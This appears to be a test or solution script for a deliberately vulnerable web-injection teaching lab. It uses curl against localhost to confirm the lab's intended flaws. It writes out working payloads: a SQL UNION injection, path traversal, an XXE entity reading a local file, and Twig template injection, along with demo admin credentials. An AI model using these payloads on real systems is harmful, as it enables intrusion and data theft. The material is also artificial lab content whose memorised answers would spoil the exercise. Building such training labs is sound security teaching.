#!/bin/sh
# Exercise declared targets from HTTP without docker exec, direct database
# reads, or mounting private files.
set -eu
BASE_URL="${BASE_URL:-http://127.0.0.1:18080}"
MANIFEST="${MANIFEST:-labs/web-injection-teaching-lab/flags/releases/1.0.0.json}"
COOKIE_JAR="$(mktemp)"
trap 'rm -f "$COOKIE_JAR"' EXIT HUP INT TERM

read_flag() {
    python3 - "$MANIFEST" "$1" <<'PY'
import json
import sys
with open(sys.argv[1], encoding="utf-8") as handle:
    print(json.load(handle)["flags"][sys.argv[2]])
PY
}

catalog="$(read_flag catalog_review)"
document="$(read_flag document_archive)"
supplier="$(read_flag supplier_import)"
template="$(read_flag email_preview)"

default_page="$(curl --fail --silent --show-error "$BASE_URL/")"
for secret in "$catalog" "$document" "$supplier" "$template"; do
    if printf '%s' "$default_page" | grep -Fq "$secret"; then
        echo "Unexpected business checkpoint disclosure in public homepage" >&2
        exit 1
    fi
done

echo 'Apache directory listing exposes the product-file folders'
file_index="$(curl --fail --silent --show-error "$BASE_URL/product-files/")"
printf '%s' "$file_index" | grep -Fq 'public/'
printf '%s' "$file_index" | grep -Fq 'private/'
private_index="$(curl --fail --silent --show-error "$BASE_URL/product-files/private/")"
printf '%s' "$private_index" | grep -Fq 'supplier-pricing.txt'
curl --fail --silent --show-error "$BASE_URL/product-files/private/supplier-pricing.txt" | grep -Fq 'Negotiated unit cost: USD 41.20'

echo 'Player checkpoint: public catalog UNION'
payload="' UNION SELECT 9001,note_text,'AUDIT','Internal',0,note_text,'/assets/product-placeholder.svg' FROM catalog_review_notes -- -"
curl --fail --silent --show-error --get --data-urlencode "category=$payload" "$BASE_URL/" | grep -Fq "$catalog"

echo 'Player checkpoint: document library traversal'
normal_document="$(curl --fail --silent --show-error "$BASE_URL/documents.php?file=shipping-policy.txt")"
if printf '%s' "$normal_document" | grep -Fq "$document"; then
    echo "Archive review leaked from normal shipping document" >&2
    exit 1
fi
curl --fail --silent --show-error --get --data-urlencode 'file=../audit/archive-review.txt' "$BASE_URL/documents.php" | grep -Fq "$document"

echo 'Player checkpoint: staff authentication'
login_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
    --cookie-jar "$COOKIE_JAR" --data-urlencode 'username=manager' \
    --data-urlencode 'password=catalog-demo-74' "$BASE_URL/admin/login.php")"
test "$login_status" = 302

echo 'Player checkpoint: XML external entity import'
xml="<?xml version=\"1.0\"?><!DOCTYPE purchaseOrder [<!ENTITY review SYSTEM \"file:///var/lib/web-injection-lab/audit/receiving-review.txt\">]><purchaseOrder><orderNumber>PO-2026-1042</orderNumber><supplier>Northstar Components</supplier><notes>&review;</notes></purchaseOrder>"
curl --fail --silent --show-error --cookie "$COOKIE_JAR" \
    --data-urlencode 'parser_mode=legacy' --data-urlencode "xml=$xml" \
    "$BASE_URL/admin/import-order.php" | grep -Fq "$supplier"
restricted_xml_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
    --cookie "$COOKIE_JAR" --data-urlencode 'parser_mode=safe' \
    --data-urlencode "xml=$xml" "$BASE_URL/admin/import-order.php")"
test "$restricted_xml_status" = 400

echo 'Player checkpoint: editable legacy Twig template'
curl --fail --silent --show-error --cookie "$COOKIE_JAR" \
    --data-urlencode 'render_mode=legacy' \
    --data-urlencode 'template_source={{ order.internalNote }}' \
    "$BASE_URL/admin/email-preview.php" | grep -Fq "$template"
sandbox_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
    --cookie "$COOKIE_JAR" --data-urlencode 'render_mode=sandbox' \
    --data-urlencode 'template_source={{ order.internalNote }}' \
    "$BASE_URL/admin/email-preview.php")"
test "$sandbox_status" = 400

echo 'Four independent business checkpoint mechanisms exercised through HTTP.'
